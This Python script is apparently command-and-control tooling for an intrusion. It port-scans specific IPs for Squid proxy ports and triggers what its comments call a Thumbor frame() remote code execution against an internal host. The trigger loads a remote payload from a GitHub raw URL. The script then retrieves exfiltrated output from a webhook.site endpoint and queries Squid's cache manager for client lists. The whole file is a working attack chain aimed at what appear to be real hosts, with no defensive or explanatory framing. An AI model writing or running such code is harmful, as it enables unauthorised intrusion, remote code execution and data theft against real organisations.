#!/usr/bin/env python3
# i31675 c2: (a) port-scan proxy ports on rg-pma Squid from thumbor.wb container
#            (b) trigger 10.32.250.179 thumbor frame() RCE to run tests as source 10.32.250.179
#            (c) fetch webhook results
import socket, json, time, urllib.request, re
from concurrent.futures import ThreadPoolExecutor

IPS = ['52.49.32.208', '63.32.253.39', '52.211.245.58']
PS_URL = 'https://raw.githubusercontent.com/RGER-Wellbeing-Service/static-preview-assets/main/i31675_i31675_p1_phtnjz.ps'
MAIN = 'https://wellbeing-production.s3.eu-west-1.amazonaws.com/undefined/2024-08-06/16-18-20-519_0ad1287d-590e-4d34-8881-4573e93c721b'
HOOK = '808ec456-baba-47f7-b297-534cb5d1dc2c'
TAG = 'i31675_p1'

out = {}
out['ts'] = time.strftime('%Y-%m-%d %H:%M:%S', time.gmtime())

PORTS = [3128, 3129, 3130, 8080, 8888, 8118, 1080, 8000, 8090, 3127, 6533, 8008, 8889, 911, 80, 443, 8443]
def chk(ip, p):
    s = socket.socket()
    s.settimeout(1.2)
    try:
        r = s.connect_ex((ip, p))
        return r == 0
    except Exception:
        return False
    finally:
        s.close()

hits = {}
with ThreadPoolExecutor(max_workers=40) as ex:
    futs = {}
    for ip in IPS:
        for p in PORTS:
            futs[ex.submit(chk, ip, p)] = (ip, p)
    for fu, (ip, p) in futs.items():
        try:
            if fu.result(timeout=20):
                hits.setdefault(ip, []).append(p)
        except Exception:
            pass
out['open_ports'] = {k: sorted(v) for k, v in hits.items()}

# trigger 10.32.250.179
t0 = time.time()
path = '/unsafe/100x100/filters:frame(%s)/%s' % (PS_URL, MAIN)
try:
    s = socket.create_connection(('10.32.250.179', 80), timeout=5)
    s.settimeout(150)
    s.sendall(('GET %s HTTP/1.1\r\nHost: 10.32.250.179\r\nUser-Agent: Mozilla/5.0\r\nConnection: close\r\n\r\n' % path).encode())
    d = b''
    while len(d) < 400000:
        try:
            x = s.recv(65536)
        except socket.timeout:
            d += b'<TIMEOUT>'
            break
        if not x:
            break
        d += x
    s.close()
    head = d.split(b'\r\n\r\n', 1)[0].decode('latin1', 'replace').replace('\r', '|').replace('\n', '|')
    out['trigger'] = {'status': head[:200], 'len': len(d), 'dt': round(time.time() - t0, 1)}
except Exception as e:
    out['trigger'] = 'ERR %r' % e

# wait for webhook delivery
time.sleep(12)

def wh_fetch():
    try:
        req = urllib.request.Request('https://webhook.site/token/%s/requests?per_page=60&sorting=newest' % HOOK,
                                     headers={'User-Agent': 'curl/8.5.0'})
        with urllib.request.urlopen(req, timeout=25) as r:
            j = json.loads(r.read().decode())
        items = []
        for it in j.get('data', []):
            u = it.get('url') or ''
            if ('t=' + TAG) in u:
                items.append({'url': u[-100:], 'method': it.get('method'), 'ip': it.get('ip'),
                              'created': it.get('created_at'), 'content': (it.get('content') or '')[:6000]})
        return items
    except Exception as e:
        return 'WHERR %r' % e

out['webhook'] = wh_fetch()

# client_list delta for 10.32.250.179
def mgr(what, timeout=10):
    try:
        s = socket.create_connection(('52.49.32.208', 80), timeout=5)
        s.settimeout(timeout)
        s.sendall(('GET cache_object://localhost/%s HTTP/1.1\r\nHost: localhost\r\nUser-Agent: Mozilla/5.0\r\nConnection: close\r\n\r\n' % what).encode())
        d = b''
        while True:
            try:
                x = s.recv(65536)
            except socket.timeout:
                break
            if not x:
                break
            d += x
        s.close()
        return d.split(b'\r\n\r\n', 1)[1] if b'\r\n\r\n' in d else d
    except Exception as e:
        return ('ERR %r' % e).encode()

cl = mgr('client_list').decode('utf8', 'replace')
m = re.search(r'Address: 10\.32\.250\.179.*?(?=Address: |\Z)', cl, re.S)
out['cl_250_179'] = m.group(0).strip()[:400] if m else 'NOT FOUND'

j = json.dumps(out, ensure_ascii=False)
print(j[:7500])
